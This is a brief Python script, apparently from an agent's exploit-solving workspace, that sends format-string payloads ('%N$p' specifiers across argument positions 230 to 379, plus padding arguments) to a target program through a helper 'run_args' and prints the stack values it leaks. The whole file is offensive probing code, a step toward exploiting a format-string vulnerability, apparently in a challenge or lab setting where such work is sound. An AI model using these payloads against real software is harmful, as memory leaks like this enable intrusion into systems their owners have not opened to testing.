#!/usr/bin/env python3
import sys

sys.path.insert(0, "/work/solve/attempt-codex-01")
from payload_runner_multi import run_args

print("=== NONCE:ARGV-ADDR-MAP-168-CODEX-01 ===")
extra = [b"BBBBCC", b"DDDDDD", b"EEEEEE", b"FFFFFF", b"GGGGGG", b"HHHHHH"]
for start in range(230, 361, 20):
    fmt = ".".join(f"%{i}$p" for i in range(start, start + 20)).encode()
    rc, out, err = run_args([fmt] + extra)
    print(f"=== {start}-{start+19} rc={rc} ===")
    print(out.decode("latin-1", "replace"))
    if err:
        print("ERR", err.decode("latin-1", "replace")[:300])
